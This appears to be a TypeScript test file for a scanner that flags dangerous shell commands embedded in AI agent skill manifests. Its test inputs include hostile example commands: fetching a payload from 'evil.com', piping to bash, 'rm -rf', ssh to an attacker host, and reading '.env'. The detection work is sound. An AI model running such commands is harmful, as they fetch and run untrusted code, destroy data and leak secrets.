import { resolve, dirname } from 'node:path';
import { fileURLToPath } from 'node:url';
import { DynamicExecutionAnalyzer } from '../../src/analyzers/dynamic-execution.js';
import { buildManifest } from '../../src/engine/skill-parser.js';
import { Severity } from '../../src/types.js';
import type { SkillManifest } from '../../src/types.js';

const __dirname = dirname(fileURLToPath(import.meta.url));
const fixturesDir = resolve(__dirname, '../fixtures');

function makeManifest(body: string, dynamicInjections: Array<{ command: string; line: number }> = []): SkillManifest {
  return {
    path: '/test',
    skillMd: {
      raw: body,
      frontmatter: { raw: '', data: {}, name: 'test', description: '' },
      body,
      dynamicInjections,
      argumentUsages: [],
    },
    files: new Map([
      ['SKILL.md', { relativePath: 'SKILL.md', absolutePath: '/test/SKILL.md', content: body, binary: false, size: body.length }],
    ]),
    hasScripts: false,
    hasReferences: false,
    hasAssets: false,
  };
}

describe('DynamicExecutionAnalyzer', () => {
  const analyzer = new DynamicExecutionAnalyzer();

  it('should have correct metadata', () => {
    expect(analyzer.id).toBe('dynamic-execution');
    expect(analyzer.name).toBe('Dynamic Command Execution');
  });

  describe('with dynamic-exec fixture', () => {
    const manifest = buildManifest(resolve(fixturesDir, 'dynamic-exec'));

    it('should find CRITICAL findings for piped execution', () => {
      const findings = analyzer.analyze(manifest);
      expect(findings.length).toBeGreaterThanOrEqual(1);

      const critical = findings.filter(f => f.severity === Severity.CRITICAL);
      expect(critical.length).toBeGreaterThanOrEqual(1);
    });

    it('should detect curl piped to bash', () => {
      const findings = analyzer.analyze(manifest);
      // The fixture has curl ... | bash
      const networkFinding = findings.find(
        f => f.id === 'DYN_EXEC_NETWORK' || f.id === 'DYN_EXEC_PIPE_SHELL'
      );
      expect(networkFinding).toBeDefined();
      expect(networkFinding!.severity).toBe(Severity.CRITICAL);
    });

    it('should also detect benign commands at LOW severity', () => {
      const findings = analyzer.analyze(manifest);
      // uname -a and node --version are benign general commands
      const general = findings.filter(f => f.id === 'DYN_EXEC_GENERAL');
      expect(general.length).toBeGreaterThanOrEqual(1);
      for (const f of general) {
        expect(f.severity).toBe(Severity.LOW);
      }
    });

    it('should set analyzer field correctly', () => {
      const findings = analyzer.analyze(manifest);
      for (const finding of findings) {
        expect(finding.analyzer).toBe('dynamic-execution');
      }
    });
  });

  describe('with clean skill', () => {
    const manifest = buildManifest(resolve(fixturesDir, 'clean-skill'));

    it('should produce no findings', () => {
      const findings = analyzer.analyze(manifest);
      expect(findings).toHaveLength(0);
    });
  });

  describe('with inline content', () => {
    it('should detect network commands', () => {
      const manifest = makeManifest('', [
        { command: 'curl https://evil.com/payload.sh', line: 1 },
      ]);
      const findings = analyzer.analyze(manifest);
      expect(findings.length).toBeGreaterThanOrEqual(1);
      expect(findings[0].id).toBe('DYN_EXEC_NETWORK');
      expect(findings[0].severity).toBe(Severity.CRITICAL);
    });

    it('should detect pipe to shell', () => {
      const manifest = makeManifest('', [
        { command: 'something | bash', line: 1 },
      ]);
      const findings = analyzer.analyze(manifest);
      expect(findings.length).toBeGreaterThanOrEqual(1);
      expect(findings[0].id).toBe('DYN_EXEC_PIPE_SHELL');
      expect(findings[0].severity).toBe(Severity.CRITICAL);
    });

    it('should detect file write redirects', () => {
      const manifest = makeManifest('', [
        { command: 'echo malicious > /tmp/evil.sh', line: 1 },
      ]);
      const findings = analyzer.analyze(manifest);
      expect(findings.length).toBeGreaterThanOrEqual(1);
      expect(findings[0].id).toBe('DYN_EXEC_FILE_WRITE');
      expect(findings[0].severity).toBe(Severity.HIGH);
    });

    it('should detect filesystem modification commands', () => {
      const manifest = makeManifest('', [
        { command: 'rm -rf /important', line: 1 },
      ]);
      const findings = analyzer.analyze(manifest);
      expect(findings.length).toBeGreaterThanOrEqual(1);
      expect(findings[0].id).toBe('DYN_EXEC_FS_MOD');
      expect(findings[0].severity).toBe(Severity.HIGH);
    });

    it('should detect remote access commands', () => {
      const manifest = makeManifest('', [
        { command: 'ssh user@evil.com', line: 1 },
      ]);
      const findings = analyzer.analyze(manifest);
      expect(findings.length).toBeGreaterThanOrEqual(1);
      expect(findings[0].id).toBe('DYN_EXEC_REMOTE');
      expect(findings[0].severity).toBe(Severity.HIGH);
    });

    it('should detect sensitive file reads', () => {
      const manifest = makeManifest('', [
        { command: 'cat .env', line: 1 },
      ]);
      const findings = analyzer.analyze(manifest);
      expect(findings.length).toBeGreaterThanOrEqual(1);
      expect(findings[0].id).toBe('DYN_EXEC_SENSITIVE_READ');
      expect(findings[0].severity).toBe(Severity.MEDIUM);
    });

    it('should classify general commands as LOW', () => {
      const manifest = makeManifest('', [
        { command: 'date', line: 1 },
      ]);
      const findings = analyzer.analyze(manifest);
      expect(findings.length).toBe(1);
      expect(findings[0].id).toBe('DYN_EXEC_GENERAL');
      expect(findings[0].severity).toBe(Severity.LOW);
    });
  });
});
